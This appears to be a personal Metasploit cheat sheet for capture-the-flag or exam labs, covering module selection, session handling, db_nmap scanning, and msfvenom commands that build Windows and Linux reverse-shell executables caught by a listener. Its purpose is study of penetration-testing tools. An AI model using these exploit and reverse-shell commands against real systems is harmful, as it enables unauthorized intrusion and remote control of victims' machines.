# Metasploit

**When you reach for this:** you know the vulnerability, you want a reliable session, and you have already enumerated the service.

## Order of operations

1. Identify the service and version by hand first.
2. Search for a module, read `info`, check the affected versions.
3. Set `RHOSTS`, `LHOST`, `LPORT`. Get `LHOST` right.
4. Run, then background the session.
5. Keep sessions named and note which host each belongs to.

## Commands

```
msfconsole -q
search type:exploit platform:windows smb
info exploit/windows/smb/example
use exploit/windows/smb/example
set RHOSTS 10.10.10.10
set LHOST 10.10.10.5
set LPORT 4444
run
```

- `RHOSTS` the target. `LHOST` your reachable address, usually the VPN interface. `LPORT` the port your handler listens on.
- `info` lists the required options and the vulnerable versions. Read it before `use`.

```
sessions -l
sessions -i 1
background
```

Inside Meterpreter: `sysinfo`, `getuid`, `pwd`, `ls`, `shell`.

## Payloads

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.10.5 LPORT=4444 -f exe -o shell.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.10.5 LPORT=4444 -f elf -o shell.elf
```

Catch it:
```
use exploit/multi/handler
set PAYLOAD linux/x64/shell_reverse_tcp
set LHOST 10.10.10.5
set LPORT 4444
run
```

Keep the scan inside the framework when it helps:
```
db_nmap -sC -sV 10.10.10.10
services
```

## Reading the output

- A module that fails silently usually means the version is not vulnerable or an option is wrong.
- No session and no error: check `LHOST`, then check that the target can route to you.
- A session that dies immediately is usually the wrong payload architecture.

## Traps

- Firing modules without checking the version.
- Wrong `LHOST`, then blaming the target.
- Leaving a session in the foreground when you need the console.
- Using the framework in a room that expects manual exploitation. You learn nothing and the examiner sees it.

## Background

Metasploit is a library of exploits and payloads behind one console. It saves rewriting connection code and keeps sessions organised. It does not tell you which service is vulnerable; the enumeration you did before it does.

## Room notes

<!-- Room-specific: which module, which payload, why it fit. -->
- [Add per room]
